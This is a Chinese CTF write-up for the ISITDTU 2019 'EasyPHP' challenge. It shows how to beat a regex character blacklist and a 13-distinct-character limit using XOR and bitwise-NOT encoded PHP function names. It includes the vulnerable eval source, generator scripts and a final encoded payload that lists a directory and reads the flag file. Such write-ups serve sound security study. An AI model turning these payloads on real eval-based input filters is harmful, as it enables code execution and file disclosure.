---
title: "[ISITDTU 2019] EasyPHP：正则封死字符 + count_chars 限 13 种，用异或构造无字母数字 RCE"
date: 2026-12-10 14:31:37 +0800
categories: [CTF竞赛]
tags: [无字母数字RCE, 异或, count_chars, eval, disable_functions, ISITDTU]
---

一道经典的「不能用 Linux 命令、只能用 PHP 函数」无字母数字 RCE 题，过滤比常规题更狠：正则 /[\x00- 0-9'"`$&.,|[{_defgops\x7F]+/i 一长串黑名单字符，再叠一层 count_chars(strtolower($_),3) > 13 限制整个 payload 只能出现 13 种不同字符。绕过思路是异或：先把目标函数的每个字符和 %ff 做 XOR，得到不含黑名单字符的 url 编码串，拼成 (xxx^%ff%ff...)() 的形式让 PHP 在 eval 时还原成函数名再调用。文章把构造过程从头推到尾：先 php -r "echo urlencode(~'phpinfo')" 打 phpinfo 看 disable_functions（system/exec/passthru/shell_exec 等全被禁），于是改用纯 PHP 函数 readfile(end(scandir('.'))) 读目录；再用 print_r ^ %ff 拼出 print_r、scandir 拼出 scandir，遇到字符不够时用三个变量异或相消（c=s^d^e 这种）逐个凑出缺的字母；最后把 readfile(end(scandir(.))) 整条链用异或编码出来。文中给出每一步的 PHP 本地生成脚本、编码后的最终 payload 和异或字符对照表，是把「取反/异或构造无字母函数名 + 用 count_chars 自检字符集」这件事讲得最完整的一篇。
```
 <?php
highlight_file(__FILE__);

$_ = @$_GET['_'];
if ( preg_match('/[\x00- 0-9\'"`$&.,|[{_defgops\x7F]+/i', $_) )
    die('rosé will not do it');

if ( strlen(count_chars(strtolower($_), 0x3)) > 0xd )
    die('you are so close, omg');

eval($_);
?>
```
题目描述
Don't try to run any Linux command, just use all the PHP functions you know to get the flag.
不让使用Linux的命令
```
if ( preg_match('/[\x00- 0-9\'"`$&.,|[{_defgops\x7F]+/i', $_) )
```
```
readfile(end(scandir('.')));
```
跑phpinfo查看disable_functions
```
php -r "echo urlencode(~'phpinfo');"
%8F%97%8F%96%91%99%90
访问http://node4.anna.nssctf.cn:28340?_=(~%8F%97%8F%96%91%99%90)();
# 查看disable_functions
pcntl_alarm,pcntl_fork,pcntl_waitpid,pcntl_wait,pcntl_wifexited,pcntl_wifstopped,pcntl_wifsignaled,pcntl_wifcontinued,pcntl_wexitstatus,pcntl_wtermsig,pcntl_wstopsig,pcntl_signal,pcntl_signal_get_handler,pcntl_signal_dispatch,pcntl_get_last_error,pcntl_strerror,pcntl_sigprocmask,pcntl_sigwaitinfo,pcntl_sigtimedwait,pcntl_exec,pcntl_getpriority,pcntl_setpriority,pcntl_async_signals,system,exec,escapeshellarg,escapeshellcmd,passthru,proc_close,proc_get_status,proc_open,shell_exec,mail,imap_open,
```
构造payload
```
<?php
$_ = "print_r(scandir('.'));";
echo strlen(count_chars(strtolower($_), 0x3));
//返回15
echo "\n";
echo urlencode('print_r' ^ urldecode('%ff%ff%ff%ff%ff%ff%ff')) . '^%ff%ff%ff%ff%ff%ff%ff';
//%8F%8D%96%91%8B%A0%8D^%ff%ff%ff%ff%ff%ff%ff
echo "\n";
$a = urlencode('scandir' ^ urldecode('%ff%ff%ff%ff%ff%ff%ff'));
$b = urlencode('.' ^ urldecode('%ff'));
echo $a . '^%ff%ff%ff%ff%ff%ff%ff' . '(' . $b . '^%ff' . ')';
//%8C%9C%9E%91%9B%96%8D^%ff%ff%ff%ff%ff%ff%ff(%D1^%ff)
echo "\n";
// a = c^p^r,d = s^c^t,n = i^s^t
$dic  = 'c p r s t i';
$arr1 = explode(' ', $dic);
foreach ($arr1 as $key => $value) {
    echo "$value = " . urlencode($value ^ urldecode('%ff')) . "</br>";
}
// c = %9C,p = %8F,r = %8D,s = %8C,t = %8B,i = %96
//((%8f%8d%96%96%8b%a0%8d)^(%ff%ff%ff%ff%ff%ff%ff)^(%ff%ff%ff%8c%ff%ff%ff)^(%ff%ff%ff%8b%ff%ff%ff))(((%8c%9c%9c%96%8c%96%8d)^(%ff%ff%ff%ff%ff%ff%ff)^(%ff%ff%8f%8c%9c%ff%ff)^(%ff%ff%8d%8b%8b%ff%ff))(%d1^%ff));
// r = s^d^e,f = c^l^i,n = c^l^a
$dic  = 'd e l a';
$arr1 = explode(' ', $dic);
foreach ($arr1 as $key => $value) {
    echo "$value = " . urlencode($value ^ urldecode('%ff')) . "</br>";
}
// readfile (%8c%9A%9E%9B%99%96%93%9A)^(%ff%ff%ff%ff%ff%ff%ff%ff)
// end (%9A%91%9B)^(%ff%ff%ff)
// readfile(end(scandir(.))) ((%8c%9a%9e%9b%9c%96%93%9a)^(%ff%ff%ff%ff%ff%ff%ff%ff)^(%9b%ff%ff%ff%93%ff%ff%ff)^(%9a%ff%ff%ff%96%ff%ff%ff))(((%9a%9c%9b)^(%ff%ff%ff)^(%ff%93%ff)^(%ff%9e%ff))(((%8c%9c%9e%9c%9b%96%8c)^(%ff%ff%ff%ff%ff%ff%ff)^(%ff%ff%ff%93%ff%ff%9b)^(%ff%ff%ff%9e%ff%ff%9a))(%d1^%ff)));
```
